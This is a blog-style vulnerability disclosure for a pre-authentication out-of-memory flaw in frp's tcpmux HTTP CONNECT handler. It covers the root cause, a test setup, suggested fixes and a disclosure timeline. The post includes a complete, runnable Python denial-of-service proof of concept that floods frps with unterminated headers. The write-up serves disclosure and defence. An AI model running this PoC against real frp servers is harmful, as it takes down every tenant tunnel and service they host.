---
date: 2026-12-08
category:
  - Security Research
tag:
  - 漏洞分析
  - frp
---

# frp: pre-auth header buffering in the tcpmux muxer

My agent-based audit framework flagged the tcpmux path during a continuous audit run, and I reproduced the OOM by hand. When `tcpmuxHTTPConnectPort` is enabled, frps parses the HTTP CONNECT request with `bufio.NewReader` and `http.ReadRequest` before it looks at the route, the token or anything else. There is no byte limit on that read, only a 30 second deadline, and every byte is also copied into `libnet.NewSharedConn`'s tee buffer for replay. Twenty connections with an unterminated header were enough to OOM a 256 MiB frps in under a second.

I tested on dev a2c975e (0.72-dev) and v0.71.1. The advisory lists `<= 0.71.1` as affected.

## Root cause

`pkg/util/tcpmux/httpconnect.go`:

```go
func readHTTPConnectRequest(rd io.Reader) (*http.Request, error) {
    reader := bufio.NewReader(rd)
    return http.ReadRequest(reader)
}
```

No `io.LimitReader`, no `MaxBytesReader`, no max-header argument. `http.ReadRequest` is a package function, so the 1 MiB `DefaultMaxHeaderBytes` that `http.Server` applies never comes into play.

`getHostFromHTTPConnect` then wraps the connection with `libnet.NewSharedConn(c)`. Inside that, `io.TeeReader(conn, sc.buf)` writes into an unbounded `bytes.Buffer`. Each byte the attacker sends is held in three places: the `textproto` line buffer, the parsed `MIMEHeader` string, and the replay buffer. I measured 3.4 to 5.4 times the input size in RSS.

The accept loop in `pkg/util/vhost/vhost.go` sets only `c.SetDeadline(now + 30s)` and then calls `vhostFunc`, which parses the request. Route lookup and authentication come after that. The token in the config is never consulted for this path.

## Setup

`frps.toml`:

```toml
bindAddr = "127.0.0.1"
bindPort = 17901
proxyBindAddr = "127.0.0.1"
tcpmuxHTTPConnectPort = 17944

auth.method = "token"
auth.token = "change-me"

log.level = "info"
```

256 MiB limit for the test:

```bash
systemd-run --user --unit=frps-tcpmux \
  -p MemoryMax=256M -p MemorySwapMax=0 -p LimitNOFILE=65536 \
  /path/to/frps -c frps.toml
```

## PoC

```python
#!/usr/bin/env python3
"""frp <= 0.71.1 tcpmux HTTP CONNECT pre-auth OOM.

Usage: python3 poc.py <host> <port> [conns] [mib_per_conn]
"""
import socket
import sys
import time


def main() -> None:
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 17944
    conns = int(sys.argv[3]) if len(sys.argv) > 3 else 20
    mib = int(sys.argv[4]) if len(sys.argv) > 4 else 8

    pre = (
        b"CONNECT probe.test:443 HTTP/1.1\r\n"
        b"Host: probe.test:443\r\n"
        b"Proxy-Authorization: Basic eDp5\r\n"
        b"X-Pad: "
    )
    chunk = b"A" * (1024 * 1024)

    socks = []
    for i in range(conns):
        s = socket.create_connection((host, port), timeout=10)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
        socks.append(s)

    for s in socks:
        s.sendall(pre)

    for i in range(mib):
        for s in socks:
            s.sendall(chunk)
        print(f"[*] sent {(i + 1)} MiB per connection")

    print("[*] headers never terminated; holding connections open")
    time.sleep(120)
    for s in socks:
        s.close()


if __name__ == "__main__":
    main()
```

Same trick as the sing-box one: never send the closing `\r\n\r\n`.

## Verifying

```bash
python3 poc.py 127.0.0.1 17944 20 8
systemctl --user show frps-tcpmux -p MainPID | cut -d= -f2 | xargs -I{} ps -o rss= -p {}
```

With a 256 MiB limit the process usually dies inside a second and the log stops right after the connection line.

## Impact

frps is a single process. One OOM takes down the control listener, every vhost listener and every tenant tunnel. RSS is not returned immediately, so repeated floods keep the number climbing.

## Fix

Wrap the reader in `io.LimitReader(rd, 8-64 KiB)` before `http.ReadRequest` and return 431 when the limit is hit. Make that a server option next to `tcpmuxHTTPConnectPort` instead of relying on the hardcoded 30 seconds. Bound the `NewSharedConn` replay buffer, or only enable the tee after the request head has been validated. A per-source cap on pending mux connections, plus a shorter deadline for incomplete headers, would also help.

## Timeline

- 2026-11-25: reported to the maintainers privately
- 2026-12-03: CVE requested from MITRE CNA-LR
- 2026-12-08: publication requested on the CVE List

The CVE number will be added here once it is assigned.

## References

- `pkg/util/tcpmux/httpconnect.go`
- `pkg/util/vhost/vhost.go`
- `server/service.go`
- `golib/net/conn.go`
